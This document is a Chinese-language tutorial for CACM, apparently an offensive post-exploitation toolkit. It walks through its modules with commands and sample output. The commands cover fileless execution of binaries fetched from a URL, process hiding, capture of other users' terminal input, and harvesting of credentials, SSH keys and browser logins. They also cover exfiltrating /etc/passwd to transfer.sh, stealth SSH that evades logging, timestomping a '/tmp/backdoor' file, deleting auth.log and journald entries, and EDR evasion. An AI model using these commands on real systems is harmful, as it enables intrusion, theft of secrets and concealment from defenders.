# CACM 工具使用教程

## 📖 简介

CACM (Come and catch me) 是一个高级渗透测试工具，提供了丰富的功能模块用于信息收集、系统发现、权限维持等渗透测试活动。该工具基于 Go 语言开发，支持交互式命令行界面和单命令执行模式。

## 🚀 快速开始

## 💻 使用方式

### 启动方式

```bash
# 交互式模式
./CACM
xhelp # 交互式查看帮助

# 单命令执行模式
./CACM -c "命令名 参数"

# 显示帮助
./CACM -h
```

### 交互式界面

启动后会看到 CACM 的 ASCII 艺术字和欢迎信息：

```
 ▗▄▄▖ ▗▄▖  ▗▄▄▖▗▖  ▗▖
▐▌   ▐▌ ▐▌▐▌   ▐▛▚▞▜▌
▐▌   ▐▛▀▜▌▐▌   ▐▌  ▐▌
▝▚▄▄▖▐▌ ▐▌▝▚▄▄▖▐▌  ▐▌ tools

Come and catch me - Advanced Penetration Testing Tool
Version: v1.0 tools
Project: https://github.com/RuoJi6/CACM
```

## 🛠️ 核心功能模块

### 1. 信息收集模块

#### sub - 子域名发现
**功能**: 通过 crt.sh 和 ip.thc.org 查询目标域名的所有子域名

**ATT&CK**: T1590.005 (收集受害者网络信息)

**用法**:
```bash
# 查询单个域名
sub example.com

# 查询多个域名
sub example.com test.com

# 显示详细信息
sub example.com -v
```

**案例**:
```bash
CACM> sub baidu.com
[*] Querying crt.sh for baidu.com...
[*] Found 156 subdomains from crt.sh
[*] Querying ip.thc.org for baidu.com...
[*] Found 23 additional subdomains from ip.thc.org
[+] Total unique subdomains: 179

www.baidu.com
map.baidu.com
tieba.baidu.com
zhidao.baidu.com
...
```

#### ws - 系统信息发现
**功能**: 全面的系统信息收集，包括系统配置、网络信息、域名等

**ATT&CK**: T1082 (系统信息发现)

**用法**:
```bash
# 基本信息收集
ws

# 详细模式
ws -v

# 跳过网络信息
ws --no-network

# 输出到文件
ws -o system_info.txt
```

#### scan - 端口扫描
**功能**: 高级端口扫描器，支持服务检测，灵感来自 fscan

**ATT&CK**: T1046 (网络服务扫描)

**用法**:
```bash
# 扫描单个主机
scan 192.168.1.1

# 扫描网段
scan 192.168.1.0/24

# 指定端口
scan 192.168.1.1 -p 22,80,443,3389

# 指定线程数
scan 192.168.1.0/24 -t 100

# 服务检测
scan 192.168.1.1 -s
```

**案例**:
```bash
CACM> scan 192.168.1.1 -p 1-1000 -t 50
[*] Starting fscan-style port scan...
[*] Targets: 1 | Ports: 1000 | Threads: 50
[+] 192.168.1.1:22    SSH-2.0-OpenSSH_8.0
[+] 192.168.1.1:80    HTTP/1.1 200 OK
[+] 192.168.1.1:443   HTTPS/1.1 200 OK
[*] Scan completed in 2.3 seconds
```

### 2. 系统管理模块

#### common - 常用命令集合
**功能**: 提供常用的系统管理命令，灵感来自 hackshell

**ATT&CK**: T1083 (文件和目录发现)

**子命令**:
- `lt`: 按时间排序列出文件
- `ltr`: 递归按时间排序列出文件  
- `lss`: 按大小排序列出文件
- `lssr`: 递归按大小排序列出文件
- `psg`: 搜索进程
- `lsg`: 搜索文件

**用法**:
```bash
# 按时间列出当前目录文件
common lt

# 递归按时间列出 /var/log
common ltr /var/log

# 按大小列出 /tmp 文件
common lss /tmp

# 搜索 SSH 进程
common psg ssh

# 搜索日志文件
common lsg '\.log$'
```

#### xpty - 终端用户发现
**功能**: 显示所有终端和已登录用户信息

**ATT&CK**: T1033 (系统所有者/用户发现)

**用法**:
```bash
# 显示所有终端
xpty

# 详细模式
xpty -v

# 仅显示活跃会话
xpty --active
```

### 3. 工具下载模块

#### bin - 静态二进制下载器
**功能**: 下载各种渗透测试工具的静态编译版本

**ATT&CK**: T1105 (入口工具传输)

**用法**:
```bash
# 下载单个工具
bin nmap

# 下载多个工具
bin nmap curl jq

# 列出所有可用工具
bin list

# 搜索工具
bin search nmap

# 查看下载记录
bin info
```

**可用工具分类**:
- **网络工具**: nmap, ncat, curl, wget, socat, ping, tcpdump
- **文件工具**: fd, find, grep, awk, sed, ripgrep
- **系统工具**: ps, netstat, ss, lsof, busybox, strace
- **数据工具**: jq, base64, hexdump, xxd
- **安全工具**: naabu, fscan, searchall, dddd, gogo

**案例**:
```bash
CACM> bin nmap
[*] Downloading nmap for linux/amd64...
[*] URL: https://bin.pkgforge.dev/x86_64/nmap
[+] Downloaded to: /tmp/nmap (12.3 MB)
[+] Made executable
[*] nmap is ready to use!
```

### 4. 内存执行模块

#### memexec - 内存中执行二进制文件
**功能**: 在内存中执行二进制文件，无需写入磁盘

**ATT&CK**: T1055 (进程注入)

**用法**:
```bash
# 从标准输入执行
cat /usr/bin/id | memexec

# 从URL下载并执行
memexec https://example.com/tool

# 执行本地文件
memexec /usr/bin/nmap -sS target.com

# 执行系统命令
memexec id -u
```

**案例**:
```bash
CACM> echo "#!/bin/bash\necho 'Hello from memory!'" | memexec
[*] Executing binary from stdin...
[+] Binary loaded into memory (45 bytes)
[+] Execution successful
Hello from memory!
```

### 5. 进程管理模块

#### hide - 进程隐藏
**功能**: 隐藏指定进程，使其不被常规工具发现

**ATT&CK**: T1055 (进程注入)

**用法**:
```bash
# 隐藏指定PID的进程
hide 1234

# 列出可隐藏的进程
hide list

# 显示隐藏状态
hide status

# 恢复隐藏的进程
hide restore 1234
```

#### tit - 用户输入监控
**功能**: 监控和记录用户在终端中的输入

**ATT&CK**: T1056 (输入捕获)

**用法**:
```bash
# 列出可监控的进程
tit list

# 监控bash/zsh输入
tit read 1234

# 监控SSH会话输出
tit write 1234

# 调试模式
tit read 1234 --debug
```

**案例**:
```bash
CACM> tit list
[*] Scanning for monitorable processes...
[+] Found 3 bash processes:
  PID: 1234 - /bin/bash (user: alice)
  PID: 5678 - /bin/zsh (user: bob)
  PID: 9012 - /bin/bash (user: root)

CACM> tit read 1234
[*] Monitoring PID 1234 (/bin/bash)...
[+] Started input monitoring
[2024-01-15 10:30:15] ls -la
[2024-01-15 10:30:20] cat /etc/passwd
[2024-01-15 10:30:25] sudo su -
```

### 6. 文件操作模块

#### enc/dec - 文件加密解密
**功能**: 对文件进行加密和解密操作

**ATT&CK**: T1027 (混淆文件或信息)

**用法**:
```bash
# 加密文件
enc secret.txt

# 解密文件
dec secret.txt.enc

# 指定密码
enc secret.txt -p mypassword

# 批量加密
enc *.txt
```

#### shred - 安全删除文件
**功能**: 安全删除文件，防止数据恢复

**ATT&CK**: T1070.004 (文件删除)

**用法**:
```bash
# 安全删除单个文件
shred sensitive.txt

# 删除多个文件
shred *.log

# 指定覆写次数
shred -n 7 secret.txt

# 删除后移除文件
shred -u temp.txt
```

### 7. 网络工具模块

#### dns - DNS查询工具
**功能**: 执行各种DNS查询操作

**ATT&CK**: T1590.005 (收集受害者网络信息)

**用法**:
```bash
# 基本DNS查询
dns example.com

# 指定记录类型
dns example.com A
dns example.com MX
dns example.com TXT

# 反向DNS查询
dns -r 8.8.8.8

# 使用指定DNS服务器
dns example.com -s 8.8.8.8
```

**案例**:
```bash
CACM> dns baidu.com
[*] Resolving baidu.com...
[+] A Record: 110.242.68.66
[+] A Record: 39.156.66.10

CACM> dns baidu.com MX
[*] Querying MX records for baidu.com...
[+] MX: 10 mx.maillb.baidu.com
[+] MX: 15 mx1.baidu.com
[+] MX: 20 mx50.baidu.com
```

#### rdns - 批量反向DNS查询
**功能**: 对IP地址范围进行批量反向DNS查询，使用多个公共数据库

**ATT&CK**: T1590.005 (收集受害者网络信息)

**用法**:
```bash
# 查询单个IP
rdns 8.8.8.8

# 查询IP范围
rdns 192.168.1.1-192.168.1.100

# 查询网段
rdns 192.168.1.0/24

# 指定线程数
rdns 192.168.1.0/24 -t 50

# 详细模式
rdns 8.8.8.8 -v

# 输出到文件
rdns 192.168.1.0/24 -o rdns_results.txt
```

**案例**:
```bash
CACM> rdns 8.8.8.8
[*] Reverse DNS lookup for 8.8.8.8...
[*] Querying multiple databases...
[+] PTR: dns.google
[+] Additional info from Shodan: Google Public DNS
[+] ASN: AS15169 (Google LLC)

CACM> rdns 192.168.1.0/24 -t 20
[*] Scanning 254 IPs with 20 threads...
[+] 192.168.1.1: router.local
[+] 192.168.1.10: server01.company.local
[+] 192.168.1.15: workstation-alice.company.local
[*] Completed: 254/254 IPs scanned
```

#### dl - 多协议下载工具
**功能**: 使用多种方法下载文件，支持curl/wget/python/perl/openssl或原生Go HTTP客户端

**ATT&CK**: T1071.001 (Web协议)

**用法**:
```bash
# 基本下载
dl https://example.com/file.txt

# 指定输出文件
dl https://example.com/file.txt -o downloaded_file.txt

# 使用特定方法
dl https://example.com/file.txt -m curl
dl https://example.com/file.txt -m wget
dl https://example.com/file.txt -m python
dl https://example.com/file.txt -m perl
dl https://example.com/file.txt -m openssl
dl https://example.com/file.txt -m native

# 添加请求头
dl https://api.example.com/data -H "Authorization: Bearer token123"

# POST请求
dl https://api.example.com/submit -X POST -d "data=value"

# 设置User-Agent
dl https://example.com/file.txt -A "Mozilla/5.0 Custom Agent"

# 跟随重定向
dl https://short.url/redirect -L

# 静默模式
dl https://example.com/file.txt -s
```

**案例**:
```bash
CACM> dl https://github.com/user/repo/releases/download/v1.0/tool.tar.gz
[*] Downloading using native Go HTTP client...
[*] URL: https://github.com/user/repo/releases/download/v1.0/tool.tar.gz
[*] Size: 15.2 MB
[+] Downloaded to: tool.tar.gz
[*] Download completed successfully

CACM> dl https://api.github.com/repos/user/repo -H "Accept: application/vnd.github.v3+json"
[*] Using curl method...
[+] Response saved to: api_response.json
```

#### xbounce - TCP流量转发
**功能**: 将TCP流量转发到目标主机，实现TCP代理功能

**ATT&CK**: T1090.001 (内部代理)

**用法**:
```bash
# 基本端口转发
xbounce :8080 target.com:80

# 指定监听地址
xbounce 0.0.0.0:8080 192.168.1.100:22

# 本地端口转发
xbounce 127.0.0.1:9999 internal.server:3306

# 显示连接统计
xbounce :8080 target.com:80 -v

# 后台运行
xbounce :8080 target.com:80 -d
```

**案例**:
```bash
CACM> xbounce :8080 internal.server:80
[*] Starting TCP proxy...
[*] Listening on: 0.0.0.0:8080
[*] Forwarding to: internal.server:80
[+] Proxy started successfully
[*] Waiting for connections...
[+] New connection: 192.168.1.50:45678 -> internal.server:80
[*] Data transferred: 1.2KB upstream, 5.4KB downstream
```

#### xghostip - 幽灵IP网络操作
**功能**: 使用不存在的IP地址进行网络操作，增强隐蔽性

**ATT&CK**: T1090.003 (多跳代理)

**用法**:
```bash
# 使用幽灵IP发送请求
xghostip 10.0.0.1 target.com

# 指定源端口
xghostip 192.168.255.254 target.com -p 12345

# 发送特定数据包
xghostip 172.16.0.1 target.com:80 -d "GET / HTTP/1.1\r\nHost: target.com\r\n\r\n"

# 扫描模式
xghostip 10.10.10.10 192.168.1.0/24 -scan

# 详细模式
xghostip 192.168.0.1 target.com -v
```

**案例**:
```bash
CACM> xghostip 10.255.255.255 target.com:80
[*] Using ghost IP: 10.255.255.255
[*] Target: target.com:80
[*] Crafting packets with spoofed source...
[+] Packets sent successfully
[*] Response handling via raw sockets
```

### 8. 系统维持模块

#### xsu - 用户切换和命令执行
**功能**: 切换用户身份并执行命令

**ATT&CK**: T1134.001 (访问令牌操作)

**用法**:
```bash
# 切换到root用户
xsu root

# 切换到指定用户
xsu alice

# 执行单个命令
xsu root "id"

# 执行多个命令
xsu alice "whoami; pwd; ls -la"

# 交互式shell
xsu root -i

# 保持环境变量
xsu alice -e "echo $HOME"
```

**案例**:
```bash
CACM> xsu root "cat /etc/shadow | head -5"
[*] Switching to user: root
[*] Executing command: cat /etc/shadow | head -5
[+] Command executed successfully
root:$6$xyz...:18500:0:99999:7:::
daemon:*:18295:0:99999:7:::
bin:*:18295:0:99999:7:::
sys:*:18295:0:99999:7:::
sync:*:18295:0:99999:7:::
```

#### xhome - 隐藏临时工作目录
**功能**: 创建和管理隐藏的临时工作目录

**ATT&CK**: T1564.001 (隐藏文件和目录)

**用法**:
```bash
# 创建隐藏工作目录
xhome

# 指定目录位置
xhome /tmp/.workspace

# 显示当前工作目录
xhome show

# 切换到工作目录
xhome cd

# 清理工作目录
xhome clean

# 设置权限
xhome /opt/.tools -m 700
```

**案例**:
```bash
CACM> xhome
[*] Creating hidden temporary HOME directory...
[+] Created: /tmp/.cacm_home_a8f3d2
[+] Set permissions: 700
[+] Environment updated: HOME=/tmp/.cacm_home_a8f3d2
[*] Hidden directory ready for use

CACM> xhome show
[*] Current CACM home: /tmp/.cacm_home_a8f3d2
[*] Directory contents:
  .bashrc
  .profile
  tools/
```

#### xtmux - 隐藏tmux会话
**功能**: 创建隐藏的tmux会话，不会在tmux list-sessions中显示

**ATT&CK**: T1564.001 (隐藏文件和目录)

**用法**:
```bash
# 创建隐藏会话
xtmux new

# 创建命名隐藏会话
xtmux new -s hidden_session

# 连接到隐藏会话
xtmux attach

# 连接到指定隐藏会话
xtmux attach -s hidden_session

# 列出隐藏会话
xtmux list

# 杀死隐藏会话
xtmux kill -s hidden_session

# 在隐藏会话中执行命令
xtmux send -s hidden_session "ls -la"
```

**案例**:
```bash
CACM> xtmux new -s persistence
[*] Creating hidden tmux session: persistence
[+] Session created with hidden socket
[*] Session will not appear in 'tmux list-sessions'
[+] Connected to hidden session: persistence

# 在另一个终端
$ tmux list-sessions
# (不会显示persistence会话)

CACM> xtmux list
[*] Hidden tmux sessions:
  persistence (1 window, created 2024-01-15 10:30)
  backup_shell (2 windows, created 2024-01-15 09:15)
```

#### xssh - 隐蔽SSH连接
**功能**: 使用隐蔽特性静默登录远程主机

**ATT&CK**: T1021.004 (SSH)

**用法**:
```bash
# 基本SSH连接
xssh user@target.com

# 指定端口
xssh user@target.com -p 2222

# 使用密钥文件
xssh user@target.com -i /path/to/key

# 隐蔽模式（无日志记录）
xssh user@target.com --stealth

# 执行单个命令
xssh user@target.com "uname -a"

# 端口转发
xssh user@target.com -L 8080:localhost:80

# 动态端口转发（SOCKS代理）
xssh user@target.com -D 1080

# 后台运行
xssh user@target.com -f -N -L 8080:localhost:80
```

**案例**:
```bash
CACM> xssh admin@192.168.1.100 --stealth
[*] Establishing stealth SSH connection...
[*] Target: admin@192.168.1.100:22
[*] Disabling host key checking...
[*] Suppressing connection logs...
[+] Connected successfully
[*] Session established with stealth features

admin@target:~$ whoami
admin
admin@target:~$ w
 10:30:15 up 5 days,  2:15,  0 users,  load average: 0.00, 0.01, 0.05
# (当前连接不会显示在w命令输出中)
```

#### xscp - 隐蔽文件传输
**功能**: 使用SCP静默传输文件，具有隐蔽特性

**ATT&CK**: T1021.004 (SSH)

**用法**:
```bash
# 上传文件
xscp local_file.txt user@target.com:/tmp/

# 下载文件
xscp user@target.com:/etc/passwd ./

# 递归传输目录
xscp -r /local/dir user@target.com:/remote/dir

# 指定端口
xscp -P 2222 file.txt user@target.com:/tmp/

# 使用密钥
xscp -i /path/to/key file.txt user@target.com:/tmp/

# 隐蔽模式
xscp --stealth file.txt user@target.com:/tmp/

# 压缩传输
xscp -C large_file.tar user@target.com:/tmp/

# 保持文件属性
xscp -p file.txt user@target.com:/tmp/
```

**案例**:
```bash
CACM> xscp --stealth /etc/passwd admin@192.168.1.100:/tmp/.backup
[*] Starting stealth SCP transfer...
[*] Source: /etc/passwd
[*] Destination: admin@192.168.1.100:/tmp/.backup
[*] Suppressing transfer logs...
[+] Transfer completed: 2.1KB in 0.3s
[*] No traces left in system logs
```

### 9. 实用工具模块

#### wfind - 可写目录查找
**功能**: 查找系统中的可写目录，用于权限提升和文件存储

**ATT&CK**: T1083 (文件和目录发现)

**用法**:
```bash
# 查找所有可写目录
wfind

# 查找指定路径下的可写目录
wfind /var /tmp /opt

# 查找当前用户可写的目录
wfind --user-only

# 查找全局可写目录
wfind --world-writable

# 详细模式（显示权限）
wfind -v

# 排除常见目录
wfind --exclude-common

# 输出到文件
wfind -o writable_dirs.txt
```

**案例**:
```bash
CACM> wfind
[*] Scanning for writable directories...
[*] Checking common locations...
[+] /tmp (drwxrwxrwt)
[+] /var/tmp (drwxrwxrwt)
[+] /dev/shm (drwxrwxrwt)
[+] /home/alice (drwxr-xr-x)
[+] /var/log/apache2 (drwxr-xr-x)
[*] Found 5 writable directories

CACM> wfind --world-writable -v
[*] Scanning for world-writable directories...
[+] /tmp
    Permissions: drwxrwxrwt (1777)
    Owner: root:root
    Sticky bit: Yes
[+] /var/tmp
    Permissions: drwxrwxrwt (1777)
    Owner: root:root
    Sticky bit: Yes
```

#### hgrep - 人性化文本搜索
**功能**: 增强的grep功能，输出格式化结果，支持中文

**ATT&CK**: T1083 (文件和目录发现)

**用法**:
```bash
# 基本搜索
hgrep "password" /etc/

# 搜索密码相关信息
hgrep password

# 正则表达式搜索
hgrep -E "^admin:" /etc/passwd

# 忽略大小写
hgrep -i "error" /var/log/

# 递归搜索
hgrep -r "secret" /home/

# 搜索中文内容
hgrep "密码" /var/log/

# 显示行号
hgrep -n "config" /etc/

# 显示匹配前后的行
hgrep -C 3 "error" /var/log/syslog

# 只显示文件名
hgrep -l "password" /etc/*

# 排除二进制文件
hgrep -I "secret" /usr/bin/
```

**案例**:
```bash
CACM> hgrep password
[*] Searching for 'password' patterns...
[*] Scanning common locations...

📁 /etc/mysql/my.cnf
   Line 15: password = secret123
   Context: Database configuration file

📁 /home/alice/.bashrc
   Line 42: export DB_PASSWORD=admin123
   Context: Environment variable

📁 /var/log/auth.log
   Line 1205: Failed password for alice from 192.168.1.100
   Context: Authentication log

[+] Found 3 matches in 3 files
```

#### find_subdomains - 子域名文件搜索
**功能**: 在文件中搜索子域名信息

**ATT&CK**: T1083 (文件和目录发现)

**用法**:
```bash
# 搜索指定域名的子域名
find_subdomains example.com

# 在指定目录搜索
find_subdomains example.com /var/log /etc

# 搜索多个域名
find_subdomains example.com test.com

# 详细模式
find_subdomains example.com -v

# 输出到文件
find_subdomains example.com -o subdomains.txt

# 包含通配符域名
find_subdomains example.com --include-wildcards
```

**案例**:
```bash
CACM> find_subdomains company.com
[*] Searching for subdomains of company.com...
[*] Scanning configuration files...

📁 /etc/nginx/sites-available/default
   Line 25: server_name api.company.com;
   Line 30: server_name admin.company.com;

📁 /var/log/apache2/access.log
   Line 1523: "GET / HTTP/1.1" 200 - "mail.company.com"
   Line 2041: "POST /login HTTP/1.1" 302 - "vpn.company.com"

📁 /etc/hosts
   Line 15: 192.168.1.100 internal.company.com

[+] Found 5 unique subdomains:
  api.company.com
  admin.company.com
  mail.company.com
  vpn.company.com
  internal.company.com
```

#### transfer - 文件上传服务
**功能**: 将文件或目录上传到文件共享服务

**ATT&CK**: T1041 (数据渗透)

**用法**:
```bash
# 上传单个文件
transfer file.txt

# 上传目录
transfer /path/to/directory

# 指定服务
transfer file.txt --service bashupload
transfer file.txt --service transfer.sh
transfer file.txt --service oshi.at

# 设置过期时间
transfer file.txt --expire 7d

# 加密上传
transfer sensitive.txt --encrypt

# 批量上传
transfer *.log

# 压缩后上传
transfer /large/directory --compress
```

**案例**:
```bash
CACM> transfer /etc/passwd
[*] Uploading /etc/passwd...
[*] Using service: transfer.sh
[*] File size: 2.1KB
[+] Upload successful!
[*] Download URL: https://transfer.sh/abc123/passwd
[*] URL expires in: 14 days
[*] Direct download: curl https://transfer.sh/abc123/passwd

CACM> transfer /var/log --compress
[*] Compressing directory: /var/log
[*] Archive size: 15.2MB
[*] Uploading compressed archive...
[+] Upload successful!
[*] Download URL: https://bashupload.com/xyz789/logs.tar.gz
```

### 10. 安全检测与规避模块

#### edr - EDR/AV检测
**功能**: 检测系统中的EDR和杀毒软件产品

**ATT&CK**: T1518.001 (安全软件发现)

**用法**:
```bash
# 检测所有安全产品
edr

# 详细模式
edr -v

# 检测特定类型
edr --type av
edr --type edr
edr --type firewall

# 输出到文件
edr -o security_products.txt

# 静默模式
edr --quiet
```

**案例**:
```bash
CACM> edr
[*] Scanning for EDR/AV security products...
[*] Checking running processes...
[*] Checking installed software...
[*] Checking system services...

🛡️  Detected Security Products:
[+] CrowdStrike Falcon (EDR)
    Process: falconctl
    Service: CSFalconService
    Status: Running

[+] Windows Defender (AV)
    Process: MsMpEng.exe
    Service: WinDefend
    Status: Running

[+] Symantec Endpoint Protection (AV/EDR)
    Process: ccSvcHst.exe
    Service: SepMasterService
    Status: Running

⚠️  Recommendations:
- High detection risk environment
- Consider stealth techniques
- Avoid suspicious process names
```

#### lpe - 权限提升检测
**功能**: 运行linPEAS/winPEAS进行权限提升检测

**ATT&CK**: T1068 (利用漏洞进行权限提升)

**用法**:
```bash
# 运行权限提升检测
lpe

# 指定检测类型
lpe --linux
lpe --windows

# 详细输出
lpe -v

# 快速扫描
lpe --fast

# 输出到文件
lpe -o privesc_report.txt

# 只检查特定类别
lpe --check sudo
lpe --check suid
lpe --check capabilities
```

**案例**:
```bash
CACM> lpe
[*] Starting privilege escalation enumeration...
[*] Downloading linPEAS...
[*] Running comprehensive checks...

🔍 System Information:
[+] OS: Ubuntu 20.04.3 LTS
[+] Kernel: 5.4.0-91-generic
[+] Architecture: x86_64

⚠️  Potential Privilege Escalation Vectors:

🔴 SUID Binaries:
[+] /usr/bin/sudo (CVE-2021-3156 - Baron Samedit)
[+] /usr/bin/pkexec (CVE-2021-4034 - PwnKit)

🟡 Writable Files:
[+] /etc/passwd (world-writable!)
[+] /var/log/auth.log (group-writable)

🟢 Sudo Permissions:
[+] alice ALL=(root) NOPASSWD: /usr/bin/systemctl

💡 Recommendations:
1. Exploit sudo vulnerability (CVE-2021-3156)
2. Check systemctl sudo permissions
3. Investigate writable /etc/passwd
```

#### loot - 凭据和秘密收集
**功能**: 显示常见的秘密和凭据信息

**ATT&CK**: T1552.001 (凭据文件)

**用法**:
```bash
# 收集所有凭据
loot

# 指定类型
loot --passwords
loot --keys
loot --tokens
loot --certificates

# 搜索特定路径
loot --path /home /opt

# 详细模式
loot -v

# 输出到文件
loot -o credentials.txt

# 包含历史文件
loot --include-history
```

**案例**:
```bash
CACM> loot
[*] Collecting credentials and secrets...
[*] Scanning common locations...

🔑 SSH Keys:
[+] /home/alice/.ssh/id_rsa (2048-bit RSA)
[+] /home/bob/.ssh/id_ed25519 (Ed25519)
[+] /root/.ssh/authorized_keys (3 keys)

🔐 Password Files:
[+] /etc/shadow (readable!)
[+] /var/backups/passwd.bak
[+] /home/alice/.mysql_history (contains passwords)

🎫 Tokens & API Keys:
[+] /home/alice/.aws/credentials
[+] /opt/app/.env (DATABASE_PASSWORD=secret123)
[+] /var/log/app.log (JWT tokens in logs)

📜 Certificates:
[+] /etc/ssl/private/server.key
[+] /home/alice/.cert/client.p12

💾 Browser Data:
[+] /home/alice/.mozilla/firefox/profiles/cookies.sqlite
[+] /home/bob/.config/google-chrome/Default/Login Data

⚠️  High-Value Targets Found: 12
```

### 11. 时间戳操作模块

#### notime - 时间戳伪装执行
**功能**: 在指定文件的修改时间执行命令（需要root权限）

**ATT&CK**: T1070.006 (时间戳操作)

**用法**:
```bash
# 使用文件时间戳执行命令
notime /etc/passwd "touch /tmp/hidden_file"

# 详细模式
notime /var/log/syslog "echo 'stealth' > /tmp/log" -v

# 指定时间戳类型
notime /etc/hosts "ls -la" --mtime
notime /etc/hosts "ls -la" --atime
notime /etc/hosts "ls -la" --ctime
```

**案例**:
```bash
CACM> notime /etc/passwd "touch /tmp/backdoor"
[*] Target file: /etc/passwd
[*] File mtime: 2024-01-10 08:30:15
[*] Command: touch /tmp/backdoor
[*] Setting system time to: 2024-01-10 08:30:15
[+] Command executed at target timestamp
[*] Restoring system time...
[+] Timestamp manipulation completed

# 检查结果
$ ls -la /tmp/backdoor
-rw-r--r-- 1 root root 0 Jan 10 08:30 /tmp/backdoor
```

#### ctime - 修改文件创建时间
**功能**: 将文件的ctime设置为mtime（需要root权限）

**ATT&CK**: T1070.006 (时间戳操作)

**用法**:
```bash
# 修改单个文件
ctime /tmp/suspicious_file

# 批量修改
ctime /tmp/*.log

# 递归修改目录
ctime -r /var/log/

# 详细模式
ctime -v /tmp/file

# 备份原时间戳
ctime --backup /tmp/file
```

**案例**:
```bash
CACM> ctime /tmp/malware.exe
[*] Processing: /tmp/malware.exe
[*] Original ctime: 2024-01-15 10:30:00
[*] Target mtime: 2024-01-10 08:15:30
[+] ctime updated successfully
[*] File now appears created at: 2024-01-10 08:15:30
```

#### notime_cp - 时间戳保持复制
**功能**: 复制文件并保持所有时间戳（birth-time, ctime, mtime, atime）

**ATT&CK**: T1070.006 (时间戳操作)

**用法**:
```bash
# 基本复制
notime_cp source.txt destination.txt

# 复制目录
notime_cp -r /source/dir /dest/dir

# 详细模式
notime_cp -v source.txt dest.txt

# 保持所有属性
notime_cp -a source.txt dest.txt

# 强制覆盖
notime_cp -f source.txt existing_dest.txt
```

**案例**:
```bash
CACM> notime_cp /etc/passwd /tmp/passwd_backup
[*] Copying with timestamp preservation...
[*] Source: /etc/passwd
[*] Destination: /tmp/passwd_backup
[*] Preserving: birth-time, ctime, mtime, atime
[+] Copy completed with full timestamp preservation

# 验证时间戳
$ stat /etc/passwd /tmp/passwd_backup
  File: /etc/passwd
  Birth: 2024-01-01 00:00:00.000000000
  Modify: 2024-01-10 08:30:15.123456789
  Change: 2024-01-10 08:30:15.123456789
  Access: 2024-01-15 10:25:30.987654321

  File: /tmp/passwd_backup
  Birth: 2024-01-01 00:00:00.000000000  # 完全相同
  Modify: 2024-01-10 08:30:15.123456789  # 完全相同
  Change: 2024-01-10 08:30:15.123456789  # 完全相同
  Access: 2024-01-15 10:25:30.987654321  # 完全相同
```

### 12. 日志清理模块

#### xlog - 日志清理工具
**功能**: 从文件中删除包含指定模式的行或清理systemd日志

**ATT&CK**: T1070.003 (清除命令历史)

**用法**:
```bash
# 从文件中删除包含特定模式的行
xlog /var/log/auth.log "192.168.1.100"

# 清理多个日志文件
xlog /var/log/*.log "suspicious_activity"

# 清理systemd日志
xlog --systemd

# 清理特定服务的日志
xlog --systemd --service ssh

# 清理特定时间范围的日志
xlog --systemd --since "2024-01-15 10:00:00"

# 备份后清理
xlog --backup /var/log/auth.log "failed_login"

# 正则表达式模式
xlog -E /var/log/access.log "192\.168\.1\.(100|101|102)"

# 详细模式
xlog -v /var/log/syslog "error"
```

**案例**:
```bash
CACM> xlog /var/log/auth.log "192.168.1.100"
[*] Processing: /var/log/auth.log
[*] Pattern: 192.168.1.100
[*] Scanning file for matching lines...
[+] Found 15 matching lines
[*] Creating backup: /var/log/auth.log.backup.20240115
[*] Removing matching lines...
[+] Removed 15 lines containing '192.168.1.100'
[*] File cleaned successfully

CACM> xlog --systemd --service ssh
[*] Clearing systemd journal for service: ssh
[*] Journal size before: 45.2MB
[+] SSH service logs cleared
[*] Journal size after: 42.1MB
[*] Cleared 3.1MB of SSH logs
```

### 13. 高级扫描模块

#### np - 高级秘密扫描器
**功能**: 支持中文的高级秘密扫描器

**ATT&CK**: T1552.001 (凭据文件)

**用法**:
```bash
# 基本扫描
np /path/to/scan

# 扫描特定文件类型
np --type config /etc/

# 中文支持扫描
np --chinese /var/log/

# 深度扫描
np --deep /home/

# 输出格式化（建议使用less -R）
np /etc/ | less -R

# 扫描特定模式
np --pattern password /var/

# 排除特定目录
np --exclude /proc,/sys /

# 输出到文件
np /home/ -o secrets_report.txt
```

**案例**:
```bash
CACM> np /etc/ | less -R
[*] Advanced secret scanner with Chinese support
[*] Scanning: /etc/
[*] Patterns: passwords, keys, tokens, Chinese secrets

🔍 Configuration Files:
📁 /etc/mysql/my.cnf
   🔑 Line 15: password = secret123
   🔑 Line 23: root_password = admin456

📁 /etc/nginx/nginx.conf
   🎫 Line 45: ssl_certificate_key /etc/ssl/private/server.key

🔍 Chinese Content:
📁 /etc/app/config.ini
   🔐 Line 8: 数据库密码 = mysecret123
   🔐 Line 12: API密钥 = abc123def456

🔍 Environment Files:
📁 /etc/environment
   🎫 Line 3: AWS_SECRET_ACCESS_KEY=xyz789abc123

[+] Total secrets found: 6
[+] High-risk items: 3
```

## 🎯 实战案例

### 案例1: 完整内网渗透流程

```bash
# 1. 初始信息收集
CACM> ws -v -o system_info.txt
[*] Collecting comprehensive system information...
[+] OS: Ubuntu 20.04.3 LTS
[+] Kernel: 5.4.0-91-generic
[+] CPU: Intel(R) Xeon(R) CPU E5-2686 v4 @ 2.30GHz (4 cores)
[+] Memory: 8GB total, 2.1GB available
[+] Network interfaces: eth0 (192.168.1.50), docker0 (172.17.0.1)
[+] Domain: company.local

# 2. 检测安全产品
CACM> edr
[*] Scanning for security products...
[+] No EDR detected
[+] Basic firewall: ufw (inactive)
[⚠] Low security environment detected

# 3. 网络发现和端口扫描
CACM> scan 192.168.1.0/24 -p 22,80,443,3389,445,3306 -t 100 -s
[*] Starting comprehensive network scan...
[+] 192.168.1.10:22   SSH-2.0-OpenSSH_7.4 (Ubuntu)
[+] 192.168.1.15:80   Apache/2.4.41 (Ubuntu)
[+] 192.168.1.15:3306 MySQL 8.0.25
[+] 192.168.1.20:443  nginx/1.18.0
[+] 192.168.1.25:3389 Microsoft Terminal Services
[+] 192.168.1.30:445  Samba 4.11.6

# 4. 域名信息收集
CACM> sub company.com
[*] Querying multiple sources...
[+] Found 67 subdomains:
mail.company.com (192.168.1.15)
vpn.company.com (203.0.113.10)
admin.company.com (192.168.1.20)
api.company.com (192.168.1.25)
db.company.com (192.168.1.15)

# 5. DNS信息收集
CACM> dns company.com MX
[+] MX: 10 mail.company.com
CACM> rdns 192.168.1.0/24 -t 20
[+] 192.168.1.10: server01.company.local
[+] 192.168.1.15: web-db.company.local
[+] 192.168.1.20: admin-panel.company.local

# 6. 查找可写目录
CACM> wfind
[+] /tmp (drwxrwxrwt)
[+] /var/tmp (drwxrwxrwt)
[+] /dev/shm (drwxrwxrwt)
[+] /var/www/html/uploads (drwxrwxrwx) ⚠️
```

### 案例2: 权限提升与持久化

```bash
# 1. 权限提升检测
CACM> lpe
[*] Running privilege escalation enumeration...
[🔴] CRITICAL: /usr/bin/sudo vulnerable to CVE-2021-3156
